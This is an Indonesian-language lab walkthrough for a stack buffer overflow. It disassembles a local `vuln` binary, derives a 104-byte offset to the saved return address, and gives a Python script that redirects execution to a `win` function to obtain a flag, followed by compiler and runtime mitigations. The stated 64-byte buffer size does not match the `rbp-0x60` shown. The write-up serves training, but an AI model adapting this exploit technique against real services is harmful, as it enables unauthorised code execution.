# Walkthrough — Stack Buffer Overflow

1. Mulai lab, mis. target `tcp://127.0.0.1:41240`. Unduh `vuln` bila ingin analisis lokal.

2. Analisis simbol dan disassembly:

   ```bash
   chmod +x vuln
   file vuln
   nm vuln | grep -E " win$| vuln$"
   objdump -d -M intel vuln | sed -n '/<vuln>:/,/^$/p'
   ```

   Contoh alamat: `win` di `0x401166`, `vuln` di `0x401201`. Pada `vuln`, buffer berada di
   `lea rax,[rbp-0x60]` (64 byte) sehingga layout:

   - `buf` mulai di `rbp-0x60`
   - saved RBP di `rbp` → offset 96
   - saved RIP di `rbp+8` → offset **104**

   Alamat PIE tidak aktif (no PIE), jadi alamat `win` sama di setiap eksekusi.

3. Kirim exploit:

   ```python
   import socket, struct
   win = 0x401166  # ganti dengan hasil nm vuln
   payload = b"A" * 104 + struct.pack("<Q", win)
   s = socket.create_connection(("127.0.0.1", 41240), timeout=5)
   s.sendall(payload)
   s.shutdown(socket.SHUT_WR)
   data = b""
   while True:
       chunk = s.recv(4096)
       if not chunk:
           break
       data += chunk
   print(data.decode("latin-1"))
   ```

   Output memuat `[+] Akses istimewa tercapai. Flag: LKS{...}`. Submit flag.

# Mitigasi

- Gunakan `fgets`/`read` dengan batas ukuran buffer dan validasi panjang.
- Kompilasi dengan `-fstack-protector-strong -fPIE -pie -D_FORTIFY_SOURCE=2 -O2` dan aktifkan NX/ASLR.
- Jalankan layanan dengan least privilege (bukan root) dan sandbox; jangan menaruh flag di environment proses yang bisa dibaca sembarang kode.
